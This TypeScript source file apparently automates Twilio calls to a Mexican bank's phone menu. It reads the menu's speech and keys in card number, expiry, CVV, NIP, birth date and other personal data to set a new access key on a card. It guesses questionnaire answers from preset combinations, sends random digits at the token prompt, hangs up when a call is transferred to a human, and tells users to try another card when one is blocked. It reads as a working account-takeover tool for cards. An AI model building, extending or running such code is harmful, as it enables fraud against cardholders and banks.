// artifacts/api-server/src/twilio/clave.ts
import twilio from "twilio";
import {
  isInvalidSpeech,
  listenThen,
  RANDOM_TOKEN_LENGTH,
  seededDigits,
} from "./twiml";

export const FIXED_CLAVE_NIP = "2402";
export const FIXED_CLAVE_PHONE = "9994357898";
export const FIXED_CLAVE_CP = "86250";

/** Callbacks totales antes de cortar: un IVR que repite prompts no puede girar sin fin. */
export const MAX_QUESTION_CALLBACKS = 40;

/** Preguntas que esperan a que el IVR termine de decir las opciones. */
const QUESTIONNAIRE_SPEECH_TIMEOUT = 1;

export type ClavePhase = "greeting" | "prefix" | "questionnaire" | "confirm" | "verify" | "done";

export type QuestionKey =
  | "card"
  | "vencimiento"
  | "cvv"
  | "fechaNac"
  | "edad"
  | "cp"
  | "telefono"
  | "nip"
  | "banca"
  | "retiros"
  | "cuantasTarjetas"
  | "tarjetasCredito"
  | "otrasTarjetas"
  | "compra"
  | "otraCompra"
  | "hipotecario"
  | "automotriz"
  | "token";

export type ClaveFailReason =
  | "invalid_prefix_response"
  | "question_attempts_exhausted"
  | "questionnaire_limit"
  | "no_response"
  | "twilio_call_failed"
  | "card_blocked"
  | "card_invalid"
  | "clave_block"
  | "clave_already_set"
  | "combos_exhausted"
  | "ivr_hangup"
  | "service_unavailable"
  | "success"
  | "unknown";

export interface ClaveInputs {
  card: string;
  expiry: string;
  cvv: string;
  nip: string;
  birthDate: string;
  age: string;
  postalCode: string;
  phone: string;
}

export interface ClaveState {
  phase: ClavePhase;
  prefixStep: number;
  attempts: Partial<Record<QuestionKey, number>>;
  qcount: number;
  succeeded: boolean;
  failReason?: ClaveFailReason;
  tokenDancing: boolean;
  tokenDancingCount?: number;
  lastSpeech?: string;
  combo?: Partial<Record<QuestionKey, string>>;
  comboIndex?: number;
  pendingSaldo?: boolean;
}

export interface ClavePrefix {
  responses: string[];
  ignoreInvalid: boolean;
}

export interface BuildClaveResult {
  xml: string;
  state: ClaveState;
  justSucceeded: boolean;
  finished: boolean;
}

const PROMPT_END =
  /marca(?:r)?\b|\bdigita|\bdigite\b|\bescribe\b|\bcaptura\b|\bescucha\b|\bpresiona\b|\boprime\b/i;

/** Señales de que el prompt ya dijo las opciones ("para sí, marca uno"). */
const OPTION_CUE = /\b(?:para\s+(?:s[ií]|sin|as[ií])|para\s+no)\b/i;

/** Claves de sí/no: no esperan "captura"/"digita", sino la coletilla de opciones. */
const YESNO_KEYS = new Set<QuestionKey>([
  "tarjetasCredito",
  "compra",
  "otraCompra",
  "hipotecario",
  "automotriz",
  "banca",
]);

const YESNO_INCOMPLETE =
  /\b(?:cuentas?|tienes?|realizaste|manejas|has)\b[\s\S]*\?[^?]*$|alguna\s+compra\s+en\s+comercio\s+f[ií]sico\s*\?[^?]*$|^[^?]*cr[eé]dito\s+automotriz[^?]*\?[^?]*$/i;

const TRANSFER =
  /(?:su|tu)\s+llamada\s+(?:ser[aá]\s+transferida|ser[aá]\s+transferida\s+a)|transferida\s+a\s+un(?:\s+ejecutivo|\s+asesor)|\btransferimos\b|lo\s+comunicamos\s+con\s+una?\s+(?:asesor|operadora|ejecutivo)/i;

const TRANSFER_NEG =
  /\b(?:para|con|a)\s+un\s+(?:asesor|ejecutivo|operadora)\s+mar(?:ca|que)\b|\bsi\s+(?:quieres|deseas)\s+hablar\s+con\s+un\s+(?:asesor|ejecutivo)/i;

const SERVICE_UNAVAILABLE =
  /no\s+podemos\s+atender(?:te|lo|la)?\s+en\s+este\s+momento|servicio\s+no\s+disponible|fuera\s+de\s+servicio|intenta(?:r)?\s+m[aá]s\s+tarde/i;

const SERVICE_NEG = /\b(?:para|si|cuando)\b[\s\S]{0,30}\bdisponible\b/i;

const QUESTIONNAIRE = /\b(?:cuentas?|tienes?|realizaste|manejas|has)\b[\s\S]*\?/i;

const YESNO_ANY =
  /para\s+(?:s[ií]|sin|as[ií])\b|para\s+no\b|marca\s*(?:1|2|uno|dos)\b|realizaste\s+alguna\s+compra|manejas\s+tarjetas\s+adicionales/i;

const PARCIAL = /(?:\d+\s*de\s*\d+|\bmes\b|\bd[ií]as?\b|\ba[ñn]os?\b|\bpesos\b|saldo)/i;

const SUCCESS_KEY = /clave\s+de\s+acceso/i;
const SIX_DIGITS = /\b(?:6|seis)\s+d[ií]gitos\b/i;
const NOT_EQUAL = /no\s+(?:puede|debe)\s+ser\s+igual/i;
const ASSIGN_IMPERATIVE = /marca\s+tu\s+(?:n[uú]mero\s+de\s+)?clave|crea\s+tu\s+clave|asigna\s+tu\s+clave/i;
const VERIFY_SUCCESS = /(?:clave|contrase[ñn]a)[\s\S]{0,40}(?:creada|actualizada|registrada)|(?:creada|actualizada)\s+(?:con\s+)?[eé]xito/i;

/** El IVR dice que la clave ya existe: no es un fallo, se puede seguir. */
const CLAVE_ALREADY_SET =
  /clave\s+(?:ya\s+(?:existe|est[aá]\s+registrada)|ya\s+fue\s+(?:creada|registrada))|ya\s+(?:tienes|cuentas\s+con)\s+una\s+clave/i;

/** El IVR dice que la clave nueva debe ser distinta a la anterior. */
const SAME_CLAVE = /(?:nueva\s+)?clave[\s\S]{0,40}(?:distinta|diferente|no\s+puede\s+ser\s+igual)/i;

const RFC_RE = /^[A-ZÁÉÍÓÚÑ&]{4}\d{6}[A-Z0-9]{0,3}$/i;

const PERSONAL_KEYS = new Set<QuestionKey>(["fechaNac", "edad", "cp", "nip", "telefono"]);

export function isTransferPhrase(speech: string): boolean {
  const s = (speech ?? "").trim();
  if (!s) return false;
  if (TRANSFER_NEG.test(s)) return false;
  return TRANSFER.test(s);
}

export function isServiceUnavailablePhrase(speech: string): boolean {
  const s = (speech ?? "").trim();
  if (!s) return false;
  if (SERVICE_NEG.test(s)) return false;
  return SERVICE_UNAVAILABLE.test(s);
}

export function isClaveAlreadySetPhrase(speech: string): boolean {
  const s = (speech ?? "").trim();
  if (!s) return false;
  return CLAVE_ALREADY_SET.test(s);
}

export function isSameClavePhrase(speech: string): boolean {
  const s = (speech ?? "").trim();
  if (!s) return false;
  return SAME_CLAVE.test(s) && !SIX_DIGITS.test(s);
}

export function isSuccessPhrase(speech: string): boolean {
  const s = (speech ?? "").trim();
  if (!s) return false;
  if (SIX_DIGITS.test(s) && NOT_EQUAL.test(s)) return true;
  if (SUCCESS_KEY.test(s) && (SIX_DIGITS.test(s) || ASSIGN_IMPERATIVE.test(s) || NOT_EQUAL.test(s)))
    return true;
  if (ASSIGN_IMPERATIVE.test(s)) return true;
  if (VERIFY_SUCCESS.test(s)) return true;
  return false;
}

export function initialClaveState(): ClaveState {
  return {
    phase: "greeting",
    prefixStep: 0,
    attempts: {},
    qcount: 0,
    succeeded: false,
    tokenDancing: false,
  };
}

export function buildClavePrefix(_inputs: ClaveInputs): ClavePrefix {
  return { responses: ["5", "2"], ignoreInvalid: true };
}

const personalQuestion = (key: QuestionKey): boolean => PERSONAL_KEYS.has(key);

/** Calcula la edad real desde la fecha DDMMAAAA (no confía en el valor guardado). */
function ageFromBirthDate(birthDate: string): string {
  const dd = Number(birthDate.slice(0, 2));
  const mm = Number(birthDate.slice(2, 4));
  const yyyy = Number(birthDate.slice(4, 8));
  const now = new Date();
  let age = now.getFullYear() - yyyy;
  if (now.getMonth() + 1 < mm || (now.getMonth() + 1 === mm && now.getDate() < dd)) age--;
  return String(Math.max(0, age)).padStart(2, "0");
}

function personalValue(key: QuestionKey, inputs: ClaveInputs): string {
  const v =
    key === "fechaNac"
      ? inputs.birthDate
      : key === "edad"
        ? ageFromBirthDate(inputs.birthDate)
        : key === "cp"
          ? inputs.postalCode
          : key === "nip"
            ? inputs.nip
            : inputs.phone;
  return v.replace(/\D/g, "");
}

function bancaValue(includeToken: boolean, _attempt: number): string {
  return includeToken ? "1" : "2";
}

function playDigits(
  response: InstanceType<typeof twilio.twiml.VoiceResponse>,
  digits: string,
): void {
  response.play({ digits: `wwwwwwwwww${digits}` });
}

const OPTION_ANSWERS: Partial<Record<QuestionKey, [string, string]>> = {
  retiros: ["0", "0"],
  cuantasTarjetas: ["0", "0"],
  tarjetasCredito: ["2", "2"],
  otrasTarjetas: ["2", "2"],
  compra: ["2", "2"],
  otraCompra: ["2", "2"],
  hipotecario: ["2", "2"],
  automotriz: ["2", "2"],
  banca: ["1", "2"],
};

function playOptionDigits(
  response: InstanceType<typeof twilio.twiml.VoiceResponse>,
  digits: string,
  key: QuestionKey,
  speechResult: string,
): void {
  if (key === "otrasTarjetas") {
    response.play({ digits: `wwwwww${digits}` });
    return;
  }

  const heardOptions = OPTION_CUE.test((speechResult ?? "").toLowerCase());
  const waitTail = YESNO_KEYS.has(key) && !heardOptions;
  const lead = waitTail ? "wwwwwww" : "ww";
  response.play({ digits: `${lead}${digits}` });
}

function isPromptComplete(key: QuestionKey, speech: string): boolean {
  if (YESNO_KEYS.has(key)) {
    return OPTION_CUE.test(speech) || /marca\s*(?:1|uno|2|dos)\b/i.test(speech);
  }
  if (key === "token") {
    return /para\s+capturar\s+tu\s+token|marca\s*(?:2|dos)\b|c[oó]digo\s+que\s+aparece/i.test(speech);
  }
  if (key === "fechaNac") return /\bmes\b|\bd[ií]a\b/i.test(speech) && /\ba[ñn]o\b/i.test(speech);
  return PROMPT_END.test(speech);
}

function looksTruncated(speech: string): boolean {
  const s = speech.trim();
  if (s.length < 12) return true;
  if (PARCIAL.test(s) && !PROMPT_END.test(s)) return true;
  return false;
}

function nextQuestion(prev: QuestionKey): QuestionKey {
  const orden: QuestionKey[] = [
    "fechaNac",
    "edad",
    "cp",
    "telefono",
    "nip",
    "vencimiento",
    "cvv",
    "banca",
    "retiros",
    "cuantasTarjetas",
    "tarjetasCredito",
    "otrasTarjetas",
    "compra",
    "otraCompra",
    "hipotecario",
    "automotriz",
  ];
  const i = orden.indexOf(prev);
  return orden[Math.min(i + 1, orden.length - 1)] ?? "fechaNac";
}

export function classifyQuestion(speech: string): QuestionKey | null {
  const s = (speech ?? "").toLowerCase();
  if (!s.trim()) return null;

  if (/token/.test(s)) return "token";

  if (/hipotecari/.test(s)) return "hipotecario";
  if (/automotriz|autom[oó]vil|cr[eé]dito\s+auto/.test(s)) return "automotriz";

  if (/parte\s+posterior|tres\s+[uú]ltimos|c[oó]digo\s+de\s+seguridad|informaci[oó]n\s+de\s+tu\s+tarjeta/.test(s))
    return "cvv";

  if (/cu[aá]nt\w*\s+tarjeta|cantidad\s+de\s+tarjeta|n[uú]mero\s+de\s+tarjetas?\s+de\s+cr[eé]dito|de\s+las\s+que\s+es\s+titular|digite.*n[uú]mero.*tarjeta/.test(s))
    return "cuantasTarjetas";

  if (/otra[s]?\s+tarjeta|tarjeta[s]?\s+adicional|adicional.*tarjeta|manejas\s+tarjeta/.test(s))
    return "otrasTarjetas";

  if (/nacimiento/.test(s)) return "fechaNac";
  if (/vencimiento|(?:\S+\s+){4,}\S*\ba[ñn]o\b/.test(s)) return "vencimiento";

  if (/postal/.test(s)) return "cp";
  if (/tel[eé]f[oó]n/.test(s)) return "telefono";
  if (/\bedad\b/.test(s)) return "edad";
  if (/retiro/.test(s)) return "retiros";
  if (/\bnip\b|\bnid\b|\bnick\b|\bmip\b/.test(s)) return "nip";

  if (/n[uú]mero\s+de\s+cuenta|captura.*(n[uú]mero|pl[aá]stico|tarjeta)/.test(s))
    return "card";

  if (/banca|banco\s+en\s+l[ií]nea/.test(s)) return "banca";

  if (/tarjeta[s]?\s+de\s+cr[eé]dito/.test(s)) return "tarjetasCredito";
  if (/otra\s+compra|otro\s+consumo/.test(s)) return "otraCompra";
  if (/compra|consumo|comercio\s+f[ií]sico/.test(s)) return "compra";
  return null;
}

export function buildClaveTwiml(params: {
  inputs: ClaveInputs;
  includeToken: boolean;
  newClave: string;
  speechResult: string;
  actionBaseUrl: string;
  seed: string;
  state: ClaveState | null;
}): BuildClaveResult {
  const { inputs, includeToken, newClave, speechResult, actionBaseUrl, seed } = params;
  const VoiceResponse = twilio.twiml.VoiceResponse;
  const response = new VoiceResponse();

  const state: ClaveState = params.state
    ? { ...params.state, attempts: { ...params.state.attempts } }
    : initialClaveState();

  const keepListening = (speechTimeout?: number | "auto"): BuildClaveResult => {
    state.qcount += 1;
    const timeout =
      speechTimeout ?? (state.phase === "questionnaire" ? QUESTIONNAIRE_SPEECH_TIMEOUT : "auto");
    listenThen(response, actionBaseUrl, timeout);
    return go();
  };

  const go = (justSucceeded = false): BuildClaveResult => ({
    xml: response.toString(),
    state,
    justSucceeded,
    finished: false,
  });

  const finish = (ok: boolean, reason?: ClaveFailReason): BuildClaveResult => {
    response.hangup();
    state.phase = "done";
    state.succeeded = ok;
    if (!ok) state.failReason = reason ?? "unknown";
    return { xml: response.toString(), state, justSucceeded: ok, finished: true };
  };

  if (state.phase === "done") {
    response.hangup();
    return { xml: response.toString(), state, justSucceeded: state.succeeded, finished: true };
  }

  const speech = (speechResult ?? "").trim();
  const s = speech.toLowerCase();
  const yesNo = /^(?:s[ií]|no|uno|dos|1|2)$/i.test(speech);

  /* ── servicio caído: cortar siempre ── */
  if (state.phase !== "greeting" && isServiceUnavailablePhrase(speech)) {
    return finish(false, "unknown");
  }

  /* ── saludo ── */
  if (state.phase === "greeting") {
    response.play({ digits: "ww5" });
    state.prefixStep = 1;
    state.phase = "prefix";
    return keepListening();
  }

  /* ── prefijo: 5 → 2 ── */
  if (state.phase === "prefix") {
    if (state.prefixStep === 1) {
      if (isInvalidSpeech(speech)) return finish(false, "invalid_prefix_response");
      response.play({ digits: "w2" });
      state.prefixStep = 2;
      state.phase = "questionnaire";
      return keepListening();
    }
    response.play({ digits: "ww222" });
    state.phase = "questionnaire";
    return keepListening();
  }

  /* ── tope de callbacks ── */
  if (state.qcount >= MAX_QUESTION_CALLBACKS) {
    return finish(false, "questionnaire_limit");
  }

  /* ── éxito: pedir la clave nueva ── */
  if (state.phase === "questionnaire" && isSuccessPhrase(speech)) {
    response.play({ digits: `2ww${newClave}` });
    state.phase = "confirm";
    return go();
  }

  /* ── confirmación: reingresar la clave ── */
  if (state.phase === "confirm") {
    response.play({ digits: `w${newClave}` });
    state.phase = "verify";
    return go();
  }

  /* ── verificación ── */
  if (state.phase === "verify") {
    if (isSuccessPhrase(speech)) return finish(true, "success");
    if (isClaveAlreadySetPhrase(speech)) return finish(true, "clave_already_set");
    if (isSameClavePhrase(speech)) return finish(false, "clave_block");
    return finish(false, "unknown");
  }

  /* ── transferencia: solo en el cuestionario ── */
  if (isTransferPhrase(speech)) {
    return finish(false, "unknown");
  }

  const detected = classifyQuestion(speech);
  if (detected === null) {
    // Ruido, silencio o mensaje de transición → seguir escuchando.
    return keepListening();
  }
  const key: QuestionKey = detected;

  // El IVR no recibió nada: reenviar la última respuesta con pausa larga.
  if (/no\s+(?:fue\s+)?recibid|no\s+se\s+recibi[oó]/i.test(speech)) {
    const lastKey = Object.keys(state.attempts).pop() as QuestionKey | undefined;
    const again =
      lastKey === "card"
        ? inputs.card
        : lastKey === "vencimiento"
          ? inputs.expiry
          : lastKey === "cvv"
            ? inputs.cvv
            : lastKey && personalQuestion(lastKey)
              ? personalValue(lastKey, inputs)
              : lastKey === "token"
                ? seededDigits(seed, (state.tokenDancingCount ?? 0) + 1, RANDOM_TOKEN_LENGTH)
                : lastKey && OPTION_ANSWERS[lastKey]
                ? lastKey === "banca"
                  ? bancaValue(includeToken, 0)
                  : (state.combo?.[lastKey] ?? OPTION_ANSWERS[lastKey]![0])
                : "";
    if (again) {
      response.play({ digits: `w${again}` });
      return keepListening();
    }
  }

  const fechaNacActive = (state.attempts.fechaNac ?? 0) > 0;
  const fechaIntro = state.attempts.fechaNac === undefined;

  /* ── fecha de nacimiento: intro, parciales y confirmación ── */
  if (key === "fechaNac" && fechaIntro) {
    state.attempts.fechaNac = 0;
    if (!isPromptComplete(key, speech)) return keepListening();
    playDigits(response, inputs.birthDate);
    state.attempts.fechaNac = 1;
    return keepListening();
  }

  if (key === "fechaNac" && fechaNacActive) {
    if (looksTruncated(speech)) return keepListening();
    if (isPromptComplete(key, speech)) {
      playDigits(response, inputs.birthDate);
      state.attempts.fechaNac = (state.attempts.fechaNac ?? 0) + 1;
    }
    return keepListening();
  }

  /* ── prompt incompleto: esperar ── */
  if (!isPromptComplete(key, speech)) {
    return keepListening();
  }

  /* ── token: marcar 2 y bailar hasta que el IVR pida el año ── */
  if (key === "token") {
    if (state.tokenDancing) {
      if (/\ba[ñn]o\b/i.test(speech)) {
        state.tokenDancing = false;
        state.attempts.vencimiento = (state.attempts.vencimiento ?? 0) + 1;
        playDigits(response, inputs.expiry);
        return keepListening();
      }
      const n = (state.tokenDancingCount ?? 0) + 1;
      if (n > 10) {
        state.tokenDancing = false;
        return keepListening();
      }
      state.tokenDancingCount = n;
      response.play({ digits: `ww${seededDigits(seed, n, RANDOM_TOKEN_LENGTH)}` });
      return keepListening();
    }
    state.tokenDancing = true;
    state.tokenDancingCount = 0;
    state.attempts.token = (state.attempts.token ?? 0) + 1;
    response.play({ digits: "ww2" });
    return keepListening();
  }

  /* ── tarjeta / vencimiento / CVV ── */
  if (key === "card" || key === "vencimiento" || key === "cvv") {
    const attempt = state.attempts[key] ?? 0;
    if (attempt >= 3) return finish(false, "question_attempts_exhausted");
    const valor =
      key === "card" ? inputs.card : key === "vencimiento" ? inputs.expiry : inputs.cvv;
    playDigits(response, valor);
    state.attempts[key] = attempt + 1;
    return keepListening();
  }

  /* ── datos personales ── */
  if (personalQuestion(key)) {
    const attempt = state.attempts[key] ?? 0;
    if (attempt >= 3) return finish(false, "question_attempts_exhausted");
    playDigits(response, personalValue(key, inputs));
    state.attempts[key] = attempt + 1;
    return keepListening();
  }

  /* ── opciones sí/no y cantidades ── */
  const attempt = state.attempts[key] ?? 0;
  if (attempt >= 3) return finish(false, "question_attempts_exhausted");

  if (key === "banca") {
    const v = bancaValue(includeToken, attempt);
    playOptionDigits(response, v, key, speech);
    state.attempts[key] = attempt + 1;
    return keepListening();
  }

  const pair = OPTION_ANSWERS[key];
  const value = state.combo?.[key] ?? (pair?.[attempt % 2] ?? pair?.[1]);
  if (!pair || !value) return keepListening();

  playOptionDigits(response, value, key, speech);
  state.attempts[key] = attempt + 1;
  return keepListening();
}

export function saldoFailureMessage(_state: ClaveState): string {
  return "❌ No se logró asignar la clave";
}

export function failPhrase(reason?: ClaveFailReason): string {
  switch (reason) {
    case "invalid_prefix_response":
      return "🥺Lo siento mucho parece que tú tarjeta tiene bloqueo de clave intenta con otra 🙏";
    case "clave_block":
      return "😯Parece que la clave nueva no cumple los requisitos, intenta con otra 🙏";
    case "question_attempts_exhausted":
    case "questionnaire_limit":
      return "🥺El banco no completó el cuestionario, intenta más tarde";
    case "service_unavailable":
      return "😯Parece que el sistema del banco no está disponible en este momento";
    case "twilio_call_failed":
      return "❌ La llamada no se pudo establecer";
    case "ivr_hangup":
      return "❌ El banco cortó la llamada antes de terminar";
    case "combos_exhausted":
      return "❌ Se agotaron los combos de respuestas";
    case "no_response":
      return "❌ El bot no recibió respuesta del banco";
    default:
      return "❌ No se logró asignar la clave";
  }
}
export const MAX_CLAVE_CALL_ATTEMPTS = 3;

export const CLAVE_COMBINATIONS: ReadonlyArray<Partial<Record<QuestionKey, string>>> = [
  { retiros: "1", cuantasTarjetas: "2", tarjetasCredito: "1", otrasTarjetas: "1", compra: "1", otraCompra: "1", hipotecario: "1", automotriz: "1" },
  { retiros: "0", cuantasTarjetas: "0", tarjetasCredito: "2", otrasTarjetas: "2", compra: "2", otraCompra: "2", hipotecario: "2", automotriz: "2" },
];
